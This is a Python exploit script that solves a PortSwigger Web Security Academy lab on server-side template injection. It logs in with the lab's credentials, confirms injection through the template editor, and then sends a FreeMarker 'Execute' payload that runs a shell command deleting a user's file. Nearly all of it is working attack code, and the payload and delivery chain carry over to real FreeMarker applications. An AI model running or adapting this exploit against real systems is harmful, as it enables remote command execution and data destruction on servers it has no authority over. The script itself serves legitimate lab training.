# python server_side_template_injection_solution_3.py -t https://0abf0059046c3d55811d255100410058.web-security-academy.net/ -u content-manager -p C0nt3ntM4n4g3r --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import urllib.parse


class ServerSideTemplateInjectionExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        """Extract CSRF token from HTML"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        return match[0] if match else None

    def login(self, username, password, follow_redirects=False):
        """Login to the application"""
        login_url = f"{self.url}/login"
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)
        
        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }
        
        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
        return res

    def change_blog_post_author_display(self, payload, follow_redirects=False):
        """Inject payload into blog-post-author-display parameter"""
        change_url = f"{self.url}/my-account/change-blog-post-author-display"
        
        # Get CSRF token from my-account page
        res_get = self.session.get(f"{self.url}/my-account")
        csrf_token = self.extract_csrf_token(res_get.text)
        
        if not csrf_token:
            print("[-] Cannot find CSRF token")
            return None
        
        data = {
            "blog-post-author-display": payload,
            "csrf": csrf_token
        }
        
        res = self.session.post(change_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /my-account/change-blog-post-author-display → {res.status_code}")
        return res

    def get_post(self, post_id, follow_redirects=False):
        """Access a post to trigger template rendering"""
        post_url = f"{self.url}/post?postId={post_id}"
        res = self.session.get(post_url, follow_redirects=follow_redirects)
        return res

    def get_first_post_id(self, follow_redirects=False):
        url = f"{self.url}/"
        res = self.session.get(url, follow_redirects=follow_redirects)
        match = re.findall(r'href="/product\?productId=(\d+)"', res.text)
        print(f"DEBUG: {match}")
        if match:
            post_id = int(match[-1])   # lấy cái cuối (productId=20)
            print(f"[+] First post_id: {post_id}")
            return post_id
        return None

    def get_editor_csrf(self, product_id=1, follow_redirects=False):
        """Mở trang editor template để lấy CSRF token."""
        url = f"{self.url}/product/template?productId={product_id}"
        res = self.session.get(url, follow_redirects=follow_redirects)
        print(f"[*] GET /product/template?productId={product_id} → {res.status_code}")
        return self.extract_csrf_token(res.text)

    def exploit_template(self, payload, product_id=1, follow_redirects=False):
        """
        Gửi payload SSTI tới /product/template?productId=... với template-action=preview.
        Payload truyền raw vào form-data; httpx sẽ tự URL-encode.
        """
        csrf_token = self.get_editor_csrf(product_id=product_id)
        if not csrf_token:
            print("[-] Cannot find CSRF token on template editor")
            return None

        url = f"{self.url}/product/template?productId={product_id}"
        data = {
            "csrf": csrf_token,
            "template": payload,
            "template-action": "preview",
        }
        res = self.session.post(url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /product/template (productId={product_id}) → {res.status_code}")
        return res


def main():
    parser = argparse.ArgumentParser(description="Lab: Server-side template injection using documentation")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (content-manager)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (C0nt3ntM4n4g3r)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = ServerSideTemplateInjectionExploit(
        args.target,
        args.username,
        args.password,
        args.proxy
    )

    # Step 1: Login
    print(f"\n[*] STEP 1: Login {exploit_bot.username}:{exploit_bot.password}")
    res = exploit_bot.login(exploit_bot.username, exploit_bot.password)
    if res.status_code != 302:
        print(f"[-] Login failed: {res.status_code}")
        return

    print(f"\n[*] STEP 2: Get first post_id")
    post_id = exploit_bot.get_first_post_id()
    print(f"DEBUG: {post_id}")


    print(f"\n[*] STEP 3: Verify SSTI with ${{7*7}}")
    res = exploit_bot.exploit_template("${7*7}", product_id=post_id)
    if res and "49" in res.text:
        print("[+] SSTI confirmed (7*7 = 49)")
    else:
        print("[!] Cannot confirm 7*7 → inspect manually")

    # Step 4: RCE - xóa file morale.txt của carlos
    print(f"\n[*] STEP 4: Execute RCE to delete /home/carlos/morale.txt")
    payload = '${"freemarker.template.utility.Execute"?new()("rm /home/carlos/morale.txt")}'
    res = exploit_bot.exploit_template(payload, product_id=post_id)
    if res:
        print(f"[+] Payload sent. Status={res.status_code}")

    # Step 5: Check solve
    print("\n[*] STEP 5: Check if lab is solved")
    res_home = exploit_bot.session.get(f"{exploit_bot.url}/", follow_redirects=True)
    if "Congratulations, you solved the lab!" in res_home.text:
        print("[*] Solved lab!")
    else:
        print("[-] Lab not solved yet. Check manually.")


if __name__ == "__main__":
    main()